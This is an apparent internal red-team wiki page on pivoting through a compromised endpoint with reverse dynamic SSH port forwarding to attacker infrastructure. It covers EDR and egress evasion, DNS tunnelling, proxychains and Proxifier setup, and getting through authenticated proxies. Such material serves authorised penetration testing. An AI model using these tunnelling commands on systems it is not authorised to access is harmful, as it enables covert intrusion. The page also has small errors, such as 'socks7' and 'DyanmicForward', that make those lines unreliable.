# SOCKS over SSH Proxying

# Table of Contents

- [Overview](#SOCKSoverSSHProxying-Overview)
- [Alternative Protocol Tunneling](#SOCKSoverSSHProxying-AlternativeProtocolTunneling)
- [Guide](#SOCKSoverSSHProxying-Guide)
  - [Linux Endpoint](#SOCKSoverSSHProxying-LinuxEndpoint)
  - [Windows Endpoint](#SOCKSoverSSHProxying-WindowsEndpoint)
  - [SSH via Authenticated Proxy](#SOCKSoverSSHProxying-SSHviaAuthenticatedProxy)
- [Tool Observations](#SOCKSoverSSHProxying-ToolObservations)
  - [Snaffler](#SOCKSoverSSHProxying-Snaffler)
- [Related Content](#SOCKSoverSSHProxying-RelatedContent)

# Overview

OPSEC Note

EDR Vendors are hipped to SSH SOCKS Proxying, its not steathly. But that is not to say its not useful. We use the **[T1572](https://attack.mitre.org/techniques/T1572/)** technique to avoid a preventive capability, not a detection capability.

**Storytime**

We can often tunnel sharphound through a SSH SOCKS Proxy without the SSH.exe process on the endpoint being squashed by EDR by using the DCOnly collection method. However when you start using a collection method that queries computers within the environment, that is often EDR squashes the process. 

Moral of the Story: SSH.exe making SMB connections is weird.

SSH clients support the ability to perform port forwarding, providing us the capability to tunnel a different network protocol through the established SSH connection; meaning our different network protocol is encapsulated by the SSH protocol.

- Local Port Forwarding
- Remote Port Forwarding
- Dynamic Port Forwarding

This article covers how we can combined remote port forwarding with dynamic port forwarding to create "dynamic remote port forwarding". Essentially we're create a dynamic port forwarding on a compromised endpoint and then sending it backwards to the mid-tier infrastructure (i.e. **[Deploy Your Own (Cloud) Remote Infrastructure](/display/STA/Deploy+Your+Own+%28Cloud%29+Remote+Infrastructure)**).

**But why do we even do this to begin with?**

Protocol SSH SOCKS tunneling as a lot of applications:

- Maybe the customer has EDR on an endpoint and blocking out tools from running and progressing the assessment. Turning the endpoint into a proxy server and running our tools elsewhere gets around the restrictions.
- Maybe the customer wants us to perform **[Web Application Penetration Test](/display/STA/Web+Application+Penetration+Test)** (or similar) from an AVD but refuse to give us privileges to install our toolkit.
- *Maybe it's Maybelline*

Now you might be already familiar with how the typical SSH Port Forwarding works, but if not check the sweet image below.

![](f61da4075b8eba8b7411cc8a7d826ca3456e7e3e1897f0bca58c479c29f9c5d4)

(local port forwarding on the left                                                    remote port forwarding on the right)

Someone with a keen eye might have noticed that dynamic port forwarding is not shown, well that is done simply as.

```
ssh -D 2222 user@gateway
```

The key is the '-D' argument, that specifies the dynamic port and is **OPENED** on the SSH client, not the SSH server. Any traffic directed at that port on the SSH client will come out through the SSH server.

**But what how do we do the reverse dynamic port forwarding?**

Well you just use the `-R` argument as you would with the `-D` argument. This will open the port on the SSH server, not the SSH client. Any traffic directed at that port on the SSH server will come out through the SSH client.

```
ssh -R 2222 user@gateway
```

Note that `-R` was introduced in later versions of the OpenSSH client (7.6 onwards). If you're bringing your own client you'll be fine, but in some living-off-the-land scenarios it may not be available.

# Alternative Protocol Tunneling

Occasionally we are blocked by egress network filtering from using the traditional SSH port (TCP/22). Sometimes we can get away with using an alternative port.

```
ssh -R 2222 -p 443 user@gateway

# go into /etc/sshd/sshd_config and change the value of the port line.
# then restart the ssh service
```

And sometimes we just can't use SSH at all, in those cases we can turn to other capabilities.

- [StinkyShoes](https://bitbucket.cybercx.com.au/projects/STATOOLS/repos/stinkyshoes/browse) (SOCKS over HTTPS)
- Microsoft Dev Tunnel (HTTPS)
- ngrok
- ligolo
- chisel
- cloudflared
- [SOCKS over RDP Proxying](/display/STA/SOCKS+over+RDP+Proxying)
- *insert a SD-WAN capability here (i.e. wireguard/tailscale)*
- *insert a C2 capability here*

# Guide

Generally speaking a Linux or Windows endpoint follow the same formula:

- SSH Client + SSH server *(DUH)*
- DNSChef
- Proxy software
  - proxychains (linux)
  - proxifier (windows)

DNSChef allows us to tunnel DNS through the tunnel to give us name resolution.

The guide is written from the perspective of the attacking endpoint being either a Linux or Windows endpoint, and there is an assumption that there is mid-tier infrastructure (meaning that it is a 2-hop tunnel).

## Linux Endpoint

### Compromised Endpoint

1. Connect to your mid-tier infrastructure  

   ```
   ssh [USER@IPADDR] -R 2222:127.0.0.1:2222 -R 53:127.0.0.1:53 -o ServerAliveInterval=60
   ```

### Mid-Tier Infrastructure

no action needed

### Attacker Endpoint

1. Install dependencies  

   ```
   sudo apt update
   sudo apt install proxychains dnschef
   ```
2. Connect to your mid-tier infrastructure  

   ```
   ssh [USER@IPADDR] -L 2222:127.0.0.1:2222 -L 53:127.0.0.1:53 -o ServerAliveInterval=60
   ```
3. Edit the proxychains configuration file  

   ```
   # Open conf file
   sudo nano /etc/proxychains4.conf
   
   # Update SOCKS line at bottom of file
   # Example
   # socks7 127.0.0.1 2222
   ```
4. Setup DNSCHEF  

   ```
   sudo dnschef --nameservers 127.0.0.1#53#tcp
   ```
5. Update your resolv.conf file.   

   You may periodically lose DNS resolution, this is likely because network manager automatically reset the resolv.conf file. Redo this step when if DNS resolution ever stops working.

     

   ```
   # Open conf file
   sudo nano /etc/resolv.conf
   
   # Update search domain to be target domain
   # example
   # search cybercx.com.au
   #
   # Add self as new nameserver above existing entries
   nameserver 127.0.0.1
   ```
6. Validate your SSH tunnels  

   ```
   sudo proxychains smbclient -L \\[DC IP]
   ```
7. Validate your DNS tunnel  

   ```
   nslookup [DC IP]
   nslookup [DC hostname]
   ```

## Windows Endpoint

The beauty of SSH is there is a native SSH binary inbuilt to modern windows builds ( `C:\Windows\System32\OpenSSH\ssh.exe`  ) that generally gets past application control.

And if not, you can download a signed copy by Microsoft from Github <https://github.com/powershell/win32-openssh/releases>

Compromised Endpoint

1. Connect to your mid-tier infrastructure  

   ```
   ssh [USER@IPADDR] -R 2222:127.0.0.1:2222 -R 53:127.0.0.1:53 -o ServerAliveInterval=60
   ```

### Mid-Tier Infrastructure

no action needed

### Attacker Endpoint

1. Setup Proxifier, it comes with a 31 day trial: <https://www.proxifier.com/>
2. Connect to your mid-tier infrastructure  

   ```
   ssh [USER@IPADDR] -L 2222:127.0.0.1:2222 -L 53:127.0.0.1:53 -o ServerAliveInterval=60
   ```
3. Configure proxifer to use the SSH tunnel  

   ```
   Proxifier > Profile > Proxy Servers > Add... > Address (127.0.0.1) > Port (2222) > Protocol (SOCKS Version 5) > Ok
   ```

     
   ![](d95bad5d28c9bb7f6ced2a28b4565a2c669d238de8bd6f748694ac2632f58327)
4. aSASDAS  

   Standard Active Directory Ports

   `88;123;135;137;138;139;389;445;636;3268;3269;3389;5985;5986;9389`

     

   ```
   Proxifier > Profile > Proxification Rules > Add... > Name (AD Ports) > Target ports (88;123;135;137;138;139;389;445;636;3268;3269;3389;5985;5986;9389) > Action (Proxy) > Ok (Ports updated from screenshot)
   ```

     
   ![](2bb22724dbdae4cfeda1056497a13484dfb06511e97c0ddd09150b5a28786df0)
5. **(OPTIONAL)** Depending on what tool is running in what userspace, you may need to set Proxifier to hook all traffic.  

   **Note**: this feature is not present on the portable version of Proxifier!

     

   ```
   Proxifier > Profile > Advanced > Services and Other Users... > Applications run by other users (TICK) > Windows services (TICK) > Ok 
   ```

     
   ![](23de98415bf95af88bed0791873468ac950f61198fe27dd9fc72382d9e589e84)

#### DNS Tunneling Setup

All of the below pertains to your DNS server.

dnschef is used to setup DNS server on the local system and redirect all communication through the explicit remote SSH tunnel configured at the top of this page.

Do **NOT** tunnel DNS through proxifier, let dnschef do it's thing. I.e. in Proxifier untick "Automatically discover DNS settings" and untick "Resolve hostnames through the proxy"

1. Download and install python3 on windows
2. Download and unpack dnschef, <https://github.com/iphelix/dnschef>
3. Launch an administrative PowerShell terminal, then use the below command to launch dnschef

   ```
   python dnschef.py --nameservers 127.0.0.1#8888#tcp
   ```

   ![](258a0362982ebc6ef0372a0a5cebcf13f94eaf38067ff17623e98b7755e7fa18)
4. Add these DNS settings

   ![](682f710f4ba01de20c381f777af36ec2ab958c1fdfff544ea5503ba6e3baefe0)

   ```
   Win + R > ncpa.cpl > Right Click Adapter > Properties > Internet Protocol Version 4 > Properties > Advanced... > DNS > Append these DNS suffixes > Add... > FQDN.local > Add > Ok > Ok > Ok 
   ```

Perform a dryrun to validate that the steps have been completed successfully. As shown in the below dry run, we were success in doing forward (FQDN and NETBIOS) and reverse DNS resolution into the target environment.

![](4c4b84f8b1c407c690d6c0eef13c890082546e850f5057734a9359d4513d0b0b)

You will need to include DNS tunneling for various activities, such as:

- Running snaffler over a SSH tunnel
- Session enumeration with sharphound

Kali

## SSH via Authenticated Proxy

SSH by default can handle unauthenticated proxies, but not proxies that require corporate creds. This is how I solved it for my recent gig, by using corkscrew.

```
apt install corkscrew
# If you can't reach apt, you can grab the deb package & copy it across manually
apt install corkscrew --print-uris
wget <url>
```

Create the authentication file

```
vim ~/.ssh/corkscrew-auth
username:password
# In my case, the AD domain was not required as part of the username, and would break if I included it
```

Create your SSH config file (for convenience)

```
Host proxy
 HostName <dyo IP>
 User sta
 Port 22
 IdentityFile /root/.ssh/dyo.pem
 ServerAliveinterval 30
 DyanmicForward 5555
 ProxyCommand corkscrew <proxy.domain.local> <proxy port> %h %p /root/.ssh/corkscrew-auth
```

The last line, **ProxyCommand**, is the magic for the authenticated proxy.

I also setup a dynamic port forward on localhost:5555 for proxychains

Windows

You can use [Bitvise SSH Client](https://www.bitvise.com/ssh-client-download). The download requires installation, but once installed somewhere (e.g. your machine), you can just copy it and run it portably: [Portable use of Bitvise SSH Client](https://www.bitvise.com/ssh-client-portable)

Bitvise's proxy support includes authenticated web proxies:

![](7d00c699081f78ff590a5e4c3a3b9b102321cb20916e47af186710a2983ea66d)

Port forwarding stuff is configured on the `Services` tab (to enable a SOCKS proxy over your SSH tunnel), or the `C2S` tab (for specific port forwards.)

SOCKS Proxy over Authenticated Proxy

In order to get a SOCKS proxy out of a HTTP connect authenticated proxy you can use both Putty.exe and SSH.exe.

Use Putty to open the first SSH tunnel and authenticate to the HTTP proxy

![](fd1f1a7f37b359029aecad17cbcc5899294c16c464b0f76e0e7c234a99996a37)

Then add a local port forward to your SSH server and SSH port

![](a9b00a03d6e58e5793690c945bd761eae4722cb74d5c036335fae196728e4d97)

So, the local port 9999 is forwarded to the SSH server over port 443 (server is configured to use 443 for SSH)

Then open ssh.exe on the client with the following command where -R is the SOCKS port, and port 9999 is the locally forwarded port on the host

```
ssh.exe -i key.pem -R 5555 -l username localhost -p 9999
```

You can then use Proxychains over port 5555 on the SSH host to proxy over SOCKS into the client network, or you can use Proxifier as per normal.

# Tool Observations

## Snaffler

Snaffler over the proxy is very particular. Preconditions:

- Your runas domain must be in the format `client\john.smith` or `client.local\john.smith`
  - `runas /netonly /user:client\john.smith powershell`
- DNS through proxifier must be disabled
- DNS chef (i.e. powershell) must be able to resolve NETBIOS and FQDN hostnames
- You must use the `-d domain.local` and `-c DCIP` flags

# Related Content

**Content by label**

There is no content with the specified labels